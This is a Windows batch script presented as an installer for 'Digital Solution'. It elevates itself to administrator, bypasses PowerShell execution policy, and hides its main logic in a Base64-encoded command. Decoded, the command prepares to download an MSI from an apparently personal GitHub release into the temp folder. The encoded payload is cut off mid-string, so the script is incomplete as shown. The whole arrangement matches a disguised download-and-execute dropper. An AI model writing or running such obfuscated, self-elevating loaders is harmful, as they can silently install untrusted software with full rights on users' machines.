@echo off
setlocal EnableExtensions
title Digital Solution Installer v1.0.60

:: Request Administrator permission
net session >nul 2>&1
if not "%errorlevel%"=="0" (
    echo Requesting Administrator permission...
    powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

:: Run the installer logic
powershell.exe -NoLogo -NoProfile -ExecutionPolicy Bypass -EncodedCommand CgAkAEUAcgByAG8AcgBBAGMAdABpAG8AbgBQAHIAZQBmAGUAcgBlAG4AYwBlACAAPQAgACcAUwB0AG8AcAAnAAoAJABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQAgAD0AIAAnAFMAaQBsAGUAbgB0AGwAeQBDAG8AbgB0AGkAbgB1AGUAJwAKAFsATgBlAHQALgBTAGUAcgB2AGkAYwBlAFAAbwBpAG4AdABNAGEAbgBhAGcAZQByAF0AOgA6AFMAZQBjAHUAcgBpAHQAeQBQAHIAbwB0AG8AYwBvAGwAIAA9ACAAWwBOAGUAdAAuAFMAZQBjAHUAcgBpAHQAeQBQAHIAbwB0AG8AYwBvAGwAVAB5AHAAZQBdADoAOgBUAGwAcwAxADIACgAKACQATQBzAGkAVQByAGwAIAA9ACAAJwBoAHQAdABwAHMAOgAvAC8AZwBpAHQAaAB1AGIALgBjAG8AbQAvAHAAcgBhAGQAaQBwAHMAaQBuAGgAYgBjAGQAZQB2AGcAYQBuAGEALQBkAGUAdgAvAEQASQBHAEkAVABBAEwALQBTAE8ATABVAFQASQBPAE4ALQBQAEUAUgBJAFMARQBSAFYASQBDAEUALwByAGUAbABlAGEAcwBlAHMALwBkAG8AdwBuAGwAbwBhAGQALwB2ADEALgAwAC4ANgAwAC8AUABlAHIAaQBTAGUAcgB2AGkAYwBlAFMAZQB0AHUAcABfAHYAMQAuADAALgA2ADAALgBtAHMAaQAnAAoAJABNAHMAaQBQAGEAdABoACAAPQAgAEoAbwBpAG4ALQBQAGEAdABoACAAJABlAG4AdgA6AFQARQBNAFAAIAAnAFAAZQByAGkAUwBlAHIAdgBpAGMAZQBTAGUAdAB1AHAAXwB2ADEALgAwAC
set "INSTALL_RESULT=%ERRORLEVEL%"

if "%INSTALL_RESULT%"=="0" (
    echo.
    echo Installation completed. This window will close automatically.
    timeout /t 5 /nobreak >nul
) else (
    echo.
    echo Installation could not be completed. Please share the error with Digital Solution support.
    pause
)

exit /b %INSTALL_RESULT%
